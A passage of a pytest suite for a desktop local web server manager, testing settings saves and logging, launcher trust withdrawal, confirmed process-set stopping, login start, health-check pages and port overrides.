    window, _ = scaled_window(qtbot, built, save_text_scale=written, save_theme=written)
    if which == "text size":
        window._text_size_actions[200].trigger()
    else:
        window.set_theme("emerald")

    message = message_of(window)
    assert "could not be saved" not in message, message
    assert "may not survive a crash" in message, message


@pytest.mark.parametrize("which", ["text size", "theme"])
def test_a_saver_s_programming_error_is_logged_and_named_as_internal(
    qtbot, built, caplog, which
) -> None:
    """review-code 2026-10-08 L07-L7: `except Exception` turned a bug in the
    saver into "could not be saved", hiding it. Narrowing the catch let the bug
    escape a menu slot instead, where Qt prints and drops it: the choice showed
    on screen, nothing was saved, and neither the banner nor the log said so
    (review-code 2026-11-04 L07-L1, LWSM-1471). Driven through the menu, the
    route where Qt swallows it. The traceback reaches the log, and the banner
    names an internal error rather than the saver's own words."""

    def broken(_value) -> None:
        raise TypeError("a bug, not a full disk")

    window, _ = scaled_window(qtbot, built, save_text_scale=broken, save_theme=broken)

    with caplog.at_level(logging.WARNING, logger="lwsm.mainwindow"):
        if which == "text size":
            window._text_size_actions[200].trigger()
        else:
            window._theme_actions["emerald"].trigger()

    assert any(r.exc_info and r.exc_info[0] is TypeError for r in caplog.records), (
        "the saver's bug left no traceback in the log"
    )
    message = message_of(window)
    assert "internal error" in message, message
    assert "a bug, not a full disk" not in message, message


@pytest.mark.parametrize("which", ["text size", "theme"])
def test_a_saved_setting_reaches_the_log(qtbot, built, caplog, which) -> None:
    """LWSM-1529 point 1. `design.md § Observability` says the app log records
    every config write; only the failures were recorded. Dies on removing the
    success record from `_save_setting`."""
    window, _ = scaled_window(
        qtbot, built, save_text_scale=lambda _v: None, save_theme=lambda _v: None
    )

    with caplog.at_level(logging.INFO, logger="lwsm.mainwindow"):
        if which == "text size":
            window._text_size_actions[200].trigger()
        else:
            window._theme_actions["emerald"].trigger()

    assert f"the {which} was saved" in caplog.text


def test_a_failed_save_is_not_also_logged_as_saved(qtbot, built, caplog) -> None:
    """LWSM-1529 point 1: the success record sits on the success path only."""

    def refuse(_value) -> None:
        raise SettingsError("nowhere to write")

    window, _ = scaled_window(qtbot, built, save_text_scale=refuse)
    with caplog.at_level(logging.INFO, logger="lwsm.mainwindow"):
        window._text_size_actions[200].trigger()

    assert "was saved" not in caplog.text


def test_a_refused_size_between_the_steps_leaves_no_tick(qtbot, built) -> None:
    """LWSM-1529 point 4. A stored size between the steps ticks nothing, so a
    refusal had no tick to put back and left the chosen entry ticked, claiming
    a size the window never took."""
    window = scaling_window(qtbot, built)
    window._text_scale = 130
    for action in window._text_size_actions.values():
        action.setChecked(False)
    window._base_point_size = 0.0

    window._text_size_actions[200].trigger()

    assert not window._text_size_actions[200].isChecked(), (
        "the refused size is still ticked"
    )


# --- LWSM-1319: withdrawing a "yes, run it" ----------------------------------


def test_the_row_menu_withdraws_trust_from_its_launcher(qtbot, built) -> None:
    """Driven through the menu Qt renders, for the hide test's reason: a direct
    call to the method would pass with the wiring missing. Dies on dropping the
    action from the row, its connection, or the controller's call."""
    window, controller = window_for(
        qtbot, built, [record("web", 3000)], FakeProbe(), managed=()
    )
    row = row_named(window, "web")

    (action,) = [a for a in row.actions() if "ask" in a.text().casefold()]
    action.trigger()

    assert controller._supervisor.trust.revoked == [Path("/srv/web")]
    assert message_of(window) == "web will ask before it starts again"
    window.shutdown()


def test_a_withdrawal_that_was_not_saved_is_not_called_lasting(qtbot, built) -> None:
    """LWSM-1474: the banner said the project "will ask before it starts again"
    while `trust.json` still held the confirmation, so after a restart Start
    ran the launcher with no prompt."""
    window, controller = window_for(
        qtbot, built, [record("web", 3000)], FakeProbe(), managed=()
    )
    controller._supervisor.trust.revoke = lambda _project: "not saved: disk full"

    window.forget_trust(Path("/srv/web"))

    message = message_of(window)
    assert message != "web will ask before it starts again", message
    assert "only until the app closes" in message, message
    assert "disk full" in message, message
    window.shutdown()


def test_a_withdrawal_that_did_not_happen_is_not_called_one(qtbot, built) -> None:
    """The project's folder did not answer, so the yes still stands."""
    from lwsm.stores import TrustNotWithdrawn

    window, controller = window_for(
        qtbot, built, [record("web", 3000)], FakeProbe(), managed=()
    )

    def refuse(_project: Path) -> None:
        raise TrustNotWithdrawn

    controller._supervisor.trust.revoke = refuse

    window.forget_trust(Path("/srv/web"))

    message = message_of(window)
    assert "will ask" not in message, message
    assert "may still start without asking" in message, message
    window.shutdown()


# --- LWSM-1301: stopping a server started elsewhere, by its process set ---------


def _foreign_tree(*pids_and_starts: tuple[int, float]):
    from lwsm.foreign import Member, Tree

    return Tree(
        members=tuple(Member(pid=pid, started=at) for pid, at in pids_and_starts),
        handles=(),
    )


def tree_window(qtbot, built, monkeypatch, trees, answers, unit=None, belongs=True):
    """One row whose holder (9999) sits in `unit`, which is the project's own
    when `belongs`; `trees` are what each enumeration returns in turn,
    `answers` what each dialog says."""
    monkeypatch.setattr(controller_module, "unit_for_pid", lambda pid: unit)
    monkeypatch.setattr(
        controller_module, "unit_belongs_to", lambda u, project: belongs
    )
    queue = list(trees)

    def enumerate_next(pid: int):
        item = queue.pop(0)
        if isinstance(item, Exception):
            raise item
        return item

    monkeypatch.setattr(mainwindow, "enumerate_tree", enumerate_next)
    asked: list = []
    replies = list(answers)

    def confirm(path, tree, changed):
        asked.append((tree, changed))
        return replies.pop(0)

    controller = build_controller(
        built, [record("theirs", 6006)], FakeProbe(6006, holder=9999), managed=[]
    )
    window = MainWindow(controller, Theme.default(), [], confirm_tree=confirm)
    qtbot.addWidget(window)
    controller.poll_once()
    qtbot.waitUntil(lambda: controller.rows()[0].holder_pid == 9999, timeout=2000)
    stops: list = []
    controller.stop_foreign_tree = lambda path, tree, **kw: stops.append(
        (path, tree, kw)
    )
    return window, controller, asked, stops


def test_a_terminal_server_is_stopped_by_the_set_the_user_saw(
    qtbot, built, monkeypatch
) -> None:
    """ADR-0004: name the set, re-enumerate after the yes, signal that set."""
    shown = _foreign_tree((9999, 1.0), (10000, 2.0))
    same = _foreign_tree((9999, 1.0), (10000, 2.0))
    window, controller, asked, stops = tree_window(
        qtbot, built, monkeypatch, [shown, same], [True]
    )
    holder = controller.holder_identity(Path("/srv/theirs"))

    window._stop_project(Path("/srv/theirs"))

    assert asked == [(shown, False)]
    assert holder is not None and holder[0] == 9999
    assert stops == [(Path("/srv/theirs"), same, {"disclosed_holder": holder})]


def test_no_to_the_set_stops_nothing(qtbot, built, monkeypatch) -> None:
    window, _, asked, stops = tree_window(
        qtbot, built, monkeypatch, [_foreign_tree((9999, 1.0))], [False]
    )

    window._stop_project(Path("/srv/theirs"))

    assert len(asked) == 1
    assert stops == []


def test_a_set_that_changed_during_the_dialog_is_asked_about_again(
    qtbot, built, monkeypatch
) -> None:
    """A child spawned, or a PID reused, while the dialog was open: the user is
    shown the new set rather than having a stale yes applied to it."""
    first = _foreign_tree((9999, 1.0))
    grown = _foreign_tree((9999, 1.0), (10001, 3.0))
    window, _, asked, stops = tree_window(
        qtbot, built, monkeypatch, [first, grown, grown, grown], [True, True]
    )

    window._stop_project(Path("/srv/theirs"))

    assert asked == [(first, False), (grown, True)]
    assert [tree for _, tree, _ in stops] == [grown]


def test_a_set_that_keeps_changing_is_offered_as_it_is_now(
    qtbot, built, monkeypatch
) -> None:
    """LWSM-1498 (LWSM-1462 a). A server whose children come and go changes its
    set on every read, so asking again after every change never let Stop
    happen. After a second change the dialog says so, and a yes stops the set
    it shows, with no read after it: only what the user saw is signalled."""
    first = _foreign_tree((9999, 1.0))
    grown = _foreign_tree((9999, 1.0), (10001, 3.0))
    regrown = _foreign_tree((9999, 1.0), (10002, 4.0))
    again = _foreign_tree((9999, 1.0), (10003, 5.0))
    window, _, asked, stops = tree_window(
        qtbot,
        built,
        monkeypatch,
        [first, grown, grown, regrown, regrown, again, again],
        [True, True, True, False],
    )

    window._stop_project(Path("/srv/theirs"))

    assert asked == [(first, 0), (grown, 1), (regrown, 2)]
    assert [tree for _, tree, _ in stops] == [regrown]


def test_the_set_dialog_says_when_the_set_keeps_changing(qtbot, built, monkeypatch):
    """LWSM-1498: the third dialog tells the user why it stops asking, and
    that a process starting after the yes is not stopped."""
    from PySide6.QtWidgets import QDialog, QLabel

    seen: list[str] = []

    def fake_exec(dialog) -> int:
        seen.append(dialog.findChild(QLabel).text())
        return QDialog.DialogCode.Rejected

    monkeypatch.setattr(QDialog, "exec", fake_exec)
    controller = build_controller(built, [record("theirs", 6006)], FakeProbe(6006))
    window = MainWindow(controller, Theme.default(), [])
    qtbot.addWidget(window)
    tree = _foreign_tree((9999, 1.0))

    for changes in (0, 1, 2):
        window._confirm_tree_dialog(Path("/srv/theirs"), tree, changes)

    assert "keep changing" not in seen[0] and "keep changing" not in seen[1]
    assert "keep changing" in seen[2], seen[2]
    assert "not stopped" in seen[2], seen[2]


def test_a_set_that_cannot_be_listed_is_reported_not_stopped(
    qtbot, built, monkeypatch
) -> None:
    from lwsm.foreign import TreeRefused

    window, _, asked, stops = tree_window(
        qtbot, built, monkeypatch, [TreeRefused("the server has already stopped")], []
    )
    reported: list = []
    monkeypatch.setattr(
        window, "_report_failure", lambda path, text: reported.append(text)
    )

    window._stop_project(Path("/srv/theirs"))

    assert asked == [] and stops == []
    assert reported == ["cannot stop theirs: the server has already stopped"]


def test_a_set_that_cannot_be_listed_is_reported_in_the_user_s_language(
    qtbot, built, monkeypatch
) -> None:
    """review-code 2026-10-08 L07-L3: the refusal was an f-string, so it never
    reached a translator."""
    from PySide6.QtCore import QCoreApplication, QTranslator

    from lwsm.foreign import TreeRefused

    class Shouting(QTranslator):
        def translate(self, context, sourceText, _disambiguation=None, n=-1) -> str:
            return sourceText.upper()

    window, _, _asked, _stops = tree_window(
        qtbot, built, monkeypatch, [TreeRefused("the server has already stopped")], []
    )
    reported: list = []
    monkeypatch.setattr(
        window, "_report_failure", lambda path, text: reported.append(text)
    )
    translator = Shouting()
    app = QCoreApplication.instance()
    assert app.installTranslator(translator)
    try:
        window._stop_project(Path("/srv/theirs"))
    finally:
        app.removeTranslator(translator)

    assert reported == ["CANNOT STOP theirs: the server has already stopped"]


def test_a_terminal_server_inside_the_terminal_s_unit_is_still_a_set(
    qtbot, built, monkeypatch
) -> None:
    """Terminals run as user services here (measured 2026-10-02). A server
    started in one sits in the terminal's unit, which is not the project's, so
    it is `running (foreign)` and stopped by its set, never by that unit."""
    shown = _foreign_tree((9999, 1.0))
    window, _, asked, stops = tree_window(
        qtbot,
        built,
        monkeypatch,
        [shown, shown],
        [True],
        unit="app-terminal@1.service",
        belongs=False,
    )

    window._stop_project(Path("/srv/theirs"))

    assert asked == [(shown, False)]
    assert len(stops) == 1


def test_a_holder_inside_a_unit_keeps_the_service_route(
    qtbot, built, monkeypatch
) -> None:
    """A unit is driven by name (LWSM-1012); the process-set dialog is only for
    a holder in no unit."""
    window, controller, asked, stops = tree_window(
        qtbot, built, monkeypatch, [], [], unit="app-x@autostart.service"
    )
    window._disclose = lambda path, holder: True
    service_stops: list = []
    controller.stop_project = lambda path, **kw: service_stops.append(path)

    window._stop_project(Path("/srv/theirs"))

    assert asked == [] and stops == []
    assert service_stops == [Path("/srv/theirs")]


def test_the_set_dialog_shows_separate_columns_and_defaults_to_cancel(
    qtbot, built, monkeypatch
) -> None:
    """ADR-0004: "pid / executable path / create-time as separate columns —
    never one formatted sentence", because a process names itself. A newline in
    a command must not reach a cell as a line break, and Cancel is the default."""
    from PySide6.QtWidgets import QDialog, QPushButton, QTableWidget

    from lwsm.foreign import Member, Tree

    seen: dict = {}

    def fake_exec(dialog) -> int:
        table = dialog.findChild(QTableWidget)
        seen["cells"] = [
            [table.item(r, c).text() for c in range(table.columnCount())]
            for r in range(table.rowCount())
        ]
        seen["default"] = [
            b.text() for b in dialog.findChildren(QPushButton) if b.isDefault()
        ]
        return QDialog.DialogCode.Rejected

    monkeypatch.setattr(QDialog, "exec", fake_exec)
    controller = build_controller(built, [record("theirs", 6006)], FakeProbe(6006))
    window = MainWindow(controller, Theme.default(), [])
    qtbot.addWidget(window)
    tree = Tree(
        members=(
            Member(pid=9999, started=0.0, exe="/usr/bin/node", cmdline="node a\nb"),
        ),
        handles=(),
    )

    assert window._confirm_tree_dialog(Path("/srv/theirs"), tree, False) is False
    pid, started, program, command = seen["cells"][0]
    assert (pid, program) == ("9999", "/usr/bin/node")
    assert "\n" not in command and started
    assert [text.replace("&", "") for text in seen["default"]] == ["Cancel"]


def test_the_process_set_dialog_opens_with_no_screen(qtbot, built, monkeypatch) -> None:
    """LWSM-1473: the dialog capped its table by `self.screen()` with no guard,
    where `_screen_area` and `_bounded_to_screen` fall back to the primary
    screen and then to no cap. With no screen it raised inside the Stop click,
    which Qt swallows, so Stop did nothing at all."""
    from PySide6.QtWidgets import QApplication, QDialog

    from lwsm.foreign import Member, Tree

    shown: list[QDialog] = []

    def fake_exec(dialog) -> int:
        shown.append(dialog)
        return QDialog.DialogCode.Rejected

    monkeypatch.setattr(QDialog, "exec", fake_exec)
    controller = build_controller(built, [record("theirs", 6006)], FakeProbe(6006))
    window = MainWindow(controller, Theme.default(), [])
    qtbot.addWidget(window)
    monkeypatch.setattr(window, "screen", lambda: None)
    monkeypatch.setattr(QApplication, "primaryScreen", staticmethod(lambda: None))
    tree = Tree(
        members=(Member(pid=9999, started=0.0, exe="/usr/bin/node", cmdline="node"),),
        handles=(),
    )

    try:
        window._confirm_tree_dialog(Path("/srv/theirs"), tree, False)
    except AttributeError as exc:
        pytest.fail(f"the dialog died with no screen: {exc}")

    assert len(shown) == 1, "the confirmation was never shown"


# --- LWSM-1038: the port a project was seen running on ------------------------


def test_the_window_saves_a_confirmed_port_once(
    qtbot, built, tmp_path: Path, monkeypatch
) -> None:
    """INV-9. Three polls: the first confirms 3000, the second sees the same,
    the third finds the project stopped. One save. Dies on a window that never
    hears of the confirmation, which leaves the port in memory only."""
    monkeypatch.setattr(controller_module, "looks_like", lambda pid, path: True)
    monkeypatch.setattr(controller_module, "unit_for_pid", lambda pid: None)
    saves: list = []
    window, controller = rescan_window(
        qtbot, built, [record("a", 3000)], tmp_path, FakeScanResult(), saves=saves
    )
    held = PortSnapshot(frozenset({3000}), {3000: 4242})

    controller._on_snapshot(held)
    controller._on_snapshot(held)
    controller._on_snapshot(PortSnapshot(frozenset()))

    assert len(saves) == 1
    (saved,) = saves[0][1]
    assert saved.confirmed_port == 3000
    window.shutdown()


class StartingSupervisor(ManagingSupervisor):
    """`ManagingSupervisor` that can also start a project, as its own child."""

    def start(
        self,
        project,
        name,
        argv,
        port,
        browser=None,
        *,
        port_chosen=False,
        socket=None,
    ) -> object:
        self._running[Path(project)] = object()
        return self._running[Path(project)]


def test_the_window_saves_a_learned_start_time_once(
    qtbot, built, tmp_path: Path
) -> None:
    """LWSM-1403 INV-6. A start that comes up after 40 s, then two polls that
    change nothing. One save, carrying the time. The port is already confirmed,
    so only the time can cause it. Dies on a window that never hears of the
    change, which leaves the time in memory only."""
    now = [1000.0]
    known = dataclasses.replace(
        record("a", 3000), argv=("./start.sh",), confirmed_port=3000
    )
    saves: list = []
    window, controller = rescan_window(
        qtbot,
        built,
        [known],
        tmp_path,
        FakeScanResult(),
        saves=saves,
        supervisor=StartingSupervisor(),
        clock=lambda: now[0],
    )
    held = PortSnapshot(frozenset({3000}), {3000: OUR_PID})

    assert controller.start_project(Path("/srv/a"))
    now[0] += 40
    controller._on_snapshot(held)
    controller._on_snapshot(held)
    controller._on_snapshot(held)

    assert controller.rows()[0].status is ProjectStatus.RUNNING
    assert len(saves) == 1
    (saved,) = saves[0][1]
    assert saved.usual_start_seconds == 40
    window.shutdown()


# --- LWSM-1034: the health check on the row -----------------------------------


def test_the_menu_turns_the_health_check_on_and_off(qtbot, built, tmp_path) -> None:
    """INV-11 of LWSM-1034: each trigger saves the switch and nothing else."""
    saves: list = []
    window, controller = browser_window(
        qtbot, built, tmp_path, [record("a", 3000)], saves
    )
    action = row_named(window, "a").health_action
    assert not action.isChecked()

    action.trigger()
    assert controller.records()[0].health_check is True
    assert row_named(window, "a").health_action.isChecked()
    row_named(window, "a").health_action.trigger()

    assert [r.health_check for _path, records, _load in saves for r in records] == [
        True,
        False,
    ]
    assert controller.records()[0] == record("a", 3000)


# --- LWSM-1027: start at login, per project -----------------------------------


def login_window(qtbot, built, tmp_path, monkeypatch, check, answer=True, unsaved=None):
    """A writable window whose launcher check and trust question are faked.
    `unsaved` is why a yes could not be saved, or None."""
    saves: list = []
    window, controller = browser_window(
        qtbot, built, tmp_path, [record("a", 3000), record("b", 3001)], saves
    )
    asked: list[tuple] = []
    trusted: list[tuple[Path, str]] = []
    monkeypatch.setattr(controller, "launcher_check", lambda path: check)

    def trust(path: Path, fingerprint: str) -> str | None:
        trusted.append((path, fingerprint))
        return unsaved

    monkeypatch.setattr(controller, "confirm_trust", trust)

    def confirm(*args: object) -> bool:
        asked.append(args)
        return answer

    monkeypatch.setattr(window, "_confirm", confirm)
    # The app itself starts at login, so nothing is asked about that.
    window._login_switch = LoginSwitch(is_on=lambda: True, turn_on=lambda: None)
    return window, controller, saves, asked, trusted


def ticked(saves) -> list[list[bool]]:
    return [[r.start_at_login for r in records] for _path, records, _load in saves]


def test_ticking_a_confirmed_project_saves_it_without_asking(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    window, controller, saves, asked, _trusted = login_window(
        qtbot, built, tmp_path, monkeypatch, check=None
    )

    row_named(window, "b").login_action.trigger()

    assert asked == []
    assert ticked(saves) == [[False, True]]
    assert row_named(window, "b").login_action.isChecked()
    assert "b will start when you log in" in window._banner_text.text()

    row_named(window, "b").login_action.trigger()
    assert ticked(saves)[-1] == [False, False]


TICKED_B = "b will start when you log in"


@pytest.mark.parametrize(
    ("answer", "problem", "saved", "said"),
    [
        (True, None, [[False, True]], TICKED_B),
        (True, ConfigFileNotDurable("no fsync"), [[False, True]], TICKED_B),
        (False, None, [], "b will not start when you log in"),
        (True, ConfigFileError("disk is full"), [[False, True], [False, False]], None),
    ],
    ids=["yes", "yes-not-durable", "no", "yes-but-not-written"],
)
def test_ticking_offers_to_start_the_app_at_login_too(
    qtbot, built, tmp_path, monkeypatch, answer, problem, saved, said
) -> None:
    """LWSM-1676. Only the app's own login start runs a ticked project, so with
    that off the tick said "will start" and nothing did."""
    window, _controller, saves, _asked, _trusted = login_window(
        qtbot, built, tmp_path, monkeypatch, check=None
    )
    turned_on: list[bool] = []
    offered: list[str] = []

    def turn_on() -> None:
        turned_on.append(True)
        if problem is not None:
            raise problem

    def ask(name: str) -> bool:
        offered.append(name)
        return answer

    window._login_switch = LoginSwitch(is_on=lambda: False, turn_on=turn_on)
    window._ask_login_start = ask

    row_named(window, "b").login_action.trigger()

    assert offered == ["b"]
    assert turned_on == ([True] if answer else [])
    assert ticked(saves) == saved
    assert row_named(window, "b").login_action.isChecked() is (said == TICKED_B)
    if said is None:
        assert "disk is full" in row_error(window, Path("/srv/b"))
    else:
        assert message_of(window) == said


def test_a_refused_save_does_not_start_the_app_at_login(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """LWSM-1698. The app was set to start at every login first, and then had no
    project to start. The tick stays, as after any refused save."""
    window, _controller, _saves, _asked, _trusted = login_window(
        qtbot, built, tmp_path, monkeypatch, check=None
    )
    turned_on: list[bool] = []
    window._login_switch = LoginSwitch(
        is_on=lambda: False, turn_on=lambda: turned_on.append(True)
    )
    window._ask_login_start = lambda _name: True

    def refuse(*_args: object, **_kwargs: object) -> None:
        raise RegistryError("the disk is full")

    window._projects_file = dataclasses.replace(window._projects_file, save=refuse)

    row_named(window, "b").login_action.trigger()

    assert turned_on == []
    assert "not saved: the disk is full" in message_of(window)
    assert row_named(window, "b").login_action.isChecked()


@pytest.mark.parametrize("route", ["the tick", "a new command"])
def test_a_yes_that_was_not_saved_before_is_saved_for_a_login_start(
    qtbot, built, tmp_path, monkeypatch, route
) -> None:
    """LWSM-1698. The yes held until the app closed, so nothing was asked, and the
    login start, which knows saved answers only, was refused."""
    if route == "the tick":
        window, controller, saves, _asked, _trusted = login_window(
            qtbot, built, tmp_path, monkeypatch, check=None
        )
    else:
        window, controller, _asked, _trusted = change_login_command(
            qtbot, built, tmp_path, monkeypatch, None
        )
        saves = []
    path = Path("/srv/b" if route == "the tick" else "/srv/a")
    answers = ["the disk is full", None]
    monkeypatch.setattr(
        controller, "why_login_yes_is_unsaved", lambda _path: answers.pop(0)
    )

    def again() -> None:
        if route == "the tick":
            window._rows[path].login_action.trigger()
        else:
            window._ask_about_login_command(path)

    again()
    assert "the disk is full" in row_error(window, path)
    assert ticked(saves) == []
    assert window._rows[path].login_action.isChecked() is (route != "the tick")

    again()
    assert answers == []
    assert window._rows[path].login_action.isChecked()


def test_a_copy_with_no_login_switch_says_the_start_depends_on_the_app(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """LWSM-1676. Run from a checkout, the app cannot start itself at login."""
    window, _controller, saves, _asked, _trusted = login_window(
        qtbot, built, tmp_path, monkeypatch, check=None
    )
    window._login_switch = None

    row_named(window, "b").login_action.trigger()

    assert ticked(saves) == [[False, True]]
    assert message_of(window) == "b will start when you log in, if this app does"


def test_ticking_asks_about_an_unconfirmed_launcher_and_a_yes_trusts_it(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    refusal = Refusal(
        resolved="/srv/b/start.sh", argv=("./start.sh",), fingerprint="fp9", port=8123
    )
    window, _controller, saves, asked, trusted = login_window(
        qtbot, built, tmp_path, monkeypatch, check=refusal
    )

    row_named(window, "b").login_action.trigger()

    assert [(args[1], args[4]) for args in asked] == [("/srv/b/start.sh", 8123)]
    assert trusted == [(Path("/srv/b"), "fp9")]
    assert ticked(saves) == [[False, True]]


def test_a_no_to_the_question_leaves_it_off_and_trusts_nothing(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    refusal = Refusal(resolved="/srv/b/start.sh", argv=("./start.sh",))
    window, _controller, saves, asked, trusted = login_window(
        qtbot, built, tmp_path, monkeypatch, check=refusal, answer=False
    )

    row_named(window, "b").login_action.trigger()

    assert len(asked) == 1
    assert trusted == []
    assert saves == []
    assert not row_named(window, "b").login_action.isChecked()
    assert "b will not start when you log in" in window._banner_text.text()


def test_a_yes_that_could_not_be_saved_leaves_the_login_start_off(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """LWSM-1605 (review row 07.4). A login start runs in a new copy of the
    app, which knows only the saved answer, so an unsaved yes would fail at
    every login with nobody there. It is left off, and the user told why.

    Dies on ticking it anyway."""
    refusal = Refusal(
        resolved="/srv/b/start.sh", argv=("./start.sh",), fingerprint="fp9"
    )
    window, controller, saves, _asked, _trusted = login_window(
        qtbot, built, tmp_path, monkeypatch, check=refusal
    )
    monkeypatch.setattr(
        controller, "confirm_trust", lambda path, fp: "No space left on device"
    )

    row_named(window, "b").login_action.trigger()

    assert saves == []
    assert not row_named(window, "b").login_action.isChecked()
    error = row_named(window, "b")._error
    assert error is not None and "No space left on device" in error.text()


def test_a_launcher_that_could_never_start_is_not_ticked(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    window, _controller, saves, asked, _trusted = login_window(
        qtbot, built, tmp_path, monkeypatch, check="b has no launcher recorded"
    )

    row_named(window, "b").login_action.trigger()

    assert asked == []
    assert saves == []
    assert not row_named(window, "b").login_action.isChecked()
    error = row_named(window, "b")._error
    assert error is not None and error.text() == "b has no launcher recorded"


def test_what_a_login_launch_missed_is_named_in_the_banner(
    qtbot, built, tmp_path
) -> None:
    window, controller = browser_window(qtbot, built, tmp_path, [record("a", 3000)])

    controller.login_start_missed.emit(("a", "b"))

    assert window._banner_text.text() == (
        "Not started when you logged in: a, b. Each one's row says why."
    )


def test_what_stopped_on_its_own_is_named_in_the_banner(qtbot, built, tmp_path) -> None:
    """LWSM-1555."""
    window, controller = browser_window(qtbot, built, tmp_path, [record("a", 3000)])

    controller.stopped_on_its_own.emit(("a",))

    assert window._banner_text.text() == "Stopped on its own: a. Its log says why."


@pytest.mark.parametrize(
    ("typed", "stored", "saved"),
    [
        ("/health", "/health", True),
        ("", None, True),
        (None, "/before", False),
        ("health", "/before", False),
    ],
    ids=["a page", "empty is the front page", "cancelled", "refused"],
)
def test_the_menu_changes_the_page_it_checks(
    qtbot, built, tmp_path, monkeypatch, typed, stored, saved
) -> None:
    """INV-11 of LWSM-1034: a page the loader would refuse is refused here,
    or the next start drops it and reports it."""
    saves: list = []
    window, controller = browser_window(
        qtbot,
        built,
        tmp_path,
        [dataclasses.replace(record("a", 3000), health_path="/before")],
        saves,
    )
    asked: list[tuple[str, str]] = []

    def ask(name: str, current: str) -> str | None:
        asked.append((name, current))
        return typed

    monkeypatch.setattr(window, "_ask_health_page", ask)
    row_named(window, "a").health_page_action.trigger()

    assert asked == [("a", "/before")]
    assert controller.records()[0].health_path == stored
    # The page and nothing else, as INV-11 says (LWSM-1398).
    assert controller.records()[0] == dataclasses.replace(
        record("a", 3000), health_path=stored
    )
    assert bool(saves) is saved
    if typed == "health":
        assert message_of(window) == "A page starts with / and has no spaces"


# --- LWSM-1014: change a project's port from the window ----------------------


@pytest.mark.parametrize(
    ("typed", "override", "confirmed", "message"),
    [
        ("6100", 6100, None, "a uses port 6100 from its next start"),
        ("", None, None, "a uses its detected port from its next start"),
        ("8080", 8080, 5002, "a uses port 8080 from its next start"),
        (None, 8080, 5002, ""),
        ("80", 8080, 5002, "A port is a whole number from 1024 to 65535"),
    ],
    ids=["a new port", "empty removes it", "unchanged", "cancelled", "refused"],
)
def test_the_menu_changes_the_port(
    qtbot, built, tmp_path, monkeypatch, typed, override, confirmed, message
) -> None:
    """Validated at entry against 1024–65535 and saved, so it survives a
    restart; the confirmed port goes whenever the override changes (LWSM-1038
    § 4.4), and stays when it does not. A refused or cancelled entry saves
    nothing."""
    saves: list = []
    before = dataclasses.replace(
        record("a", 3000), port_override=8080, confirmed_port=5002
    )
    window, controller = browser_window(qtbot, built, tmp_path, [before], saves)
    asked: list[tuple[str, str]] = []

    def ask(name: str, entry: str, _note: str) -> str | None:
        asked.append((name, entry))
        return typed

    monkeypatch.setattr(window, "_ask_port", ask)
    row_named(window, "a").change_port_action.trigger()

    assert asked == [("a", "8080")], "the entry starts at the current override"
    assert controller.records()[0] == dataclasses.replace(
        before, port_override=override, confirmed_port=confirmed
    )
    assert message_of(window) == message
    if typed not in (None, "80"):
        assert saves, "a stored override is what survives a restart"
        assert saves[-1][1][0].port_override == override
    else:
        assert not saves


def test_the_entry_starts_at_the_effective_port_when_none_was_set(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """With no override, the port the app would use is the useful default."""
    window, _ = browser_window(qtbot, built, tmp_path, [record("a", 3000)])
    asked: list[str] = []
    monkeypatch.setattr(
        window, "_ask_port", lambda _name, entry, _note: asked.append(entry)
    )

    row_named(window, "a").change_port_action.trigger()

    assert asked == ["3000"]


def test_the_entry_offers_a_free_port_and_says_so(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """LWSM-1037. The field holds the suggestion, and the note says what it is
    and what the port is now, since the field no longer shows that."""
    saves: list = []
    window, controller = browser_window(
        qtbot, built, tmp_path, [record("a", 3000), record("b", 3001)], saves
    )
    controller._on_snapshot(PortSnapshot(frozenset({3002})))
    asked: list[tuple[str, str]] = []

    def ask(_name: str, entry: str, note: str) -> str | None:
        asked.append((entry, note))
        return entry

    monkeypatch.setattr(window, "_ask_port", ask)
    row_named(window, "a").change_port_action.trigger()

    assert asked == [
        ("3003", "Now port 3000. Suggested: 3003, free and used by no other project.")
    ]
    assert controller.records()[0].port_override == 3003, "accepted, it is saved"


@pytest.mark.parametrize(
    ("note", "starts_with"),
    [("Suggested: 8000.", "Suggested: 8000.\nPort for a,"), ("", "Port for a,")],
    ids=["with a note", "without one"],
)
def test_the_real_dialog_is_given_the_entry_and_the_note(
    qtbot, built, tmp_path, monkeypatch, note, starts_with
) -> None:
    """Every other test here replaces `_ask_port`, so this one reads what the
    modal dialog is actually handed."""
    from PySide6.QtWidgets import QLabel, QLineEdit

    window, _ = browser_window(qtbot, built, tmp_path, [record("a", 3000)])
    handed: list[tuple[str, str]] = []
    answer = mainwindow.QDialog.DialogCode.Accepted

    def answered(dialog) -> int:
        field = dialog.findChild(QLineEdit)
        handed.append((dialog.findChild(QLabel).text(), field.text()))
        field.setText("8123")
        return answer

    monkeypatch.setattr(mainwindow, "_answered", answered)

    assert window._ask_port("a", "8000", note) == "8123"
    assert handed[0][0].startswith(starts_with)
    assert handed[0][1] == "8000"

    answer = mainwindow.QDialog.DialogCode.Rejected
    assert window._ask_port("a", "8000", note) is None


def test_the_suggestion_is_never_imposed(qtbot, built, tmp_path, monkeypatch) -> None:
    """The user's own number wins, and cancelling changes nothing."""
    saves: list = []
    window, controller = browser_window(
        qtbot, built, tmp_path, [record("a", 3000)], saves
    )
    controller._on_snapshot(PortSnapshot(frozenset()))

    monkeypatch.setattr(window, "_ask_port", lambda *_: None)
    row_named(window, "a").change_port_action.trigger()
    assert controller.records()[0].port_override is None
    assert not saves

    monkeypatch.setattr(window, "_ask_port", lambda *_: "4000")
    row_named(window, "a").change_port_action.trigger()
    assert controller.records()[0].port_override == 4000


def test_the_entry_claims_nothing_when_the_ports_are_unread(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """§ O5: with no socket table there is no suggestion and no note."""
    window, _ = browser_window(qtbot, built, tmp_path, [record("a", 3000)])
    asked: list[tuple[str, str]] = []

    def ask(_name: str, entry: str, note: str) -> None:
        asked.append((entry, note))

    monkeypatch.setattr(window, "_ask_port", ask)
    row_named(window, "a").change_port_action.trigger()

    assert asked == [("3000", "")]


# --- LWSM-1548: the AppImage's self-update offer ------------------------------


def _update_release(version: tuple[int, int, int]) -> update.Release:
    url = "https://github.invalid/LocalWebServerManager.AppImage"
    return update.Release(version, f"notes {version}", url, url + ".sig", 10)


